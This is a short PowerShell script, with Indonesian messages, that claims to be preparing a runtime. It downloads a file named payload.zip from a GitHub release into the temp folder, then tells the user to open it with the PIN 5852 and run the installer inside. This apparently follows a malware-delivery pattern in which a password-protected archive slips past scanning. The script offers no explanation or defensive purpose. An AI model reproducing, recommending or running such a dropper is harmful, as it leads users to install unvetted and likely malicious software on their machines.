$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-0k.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/hyandongna/peroxy-0k/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
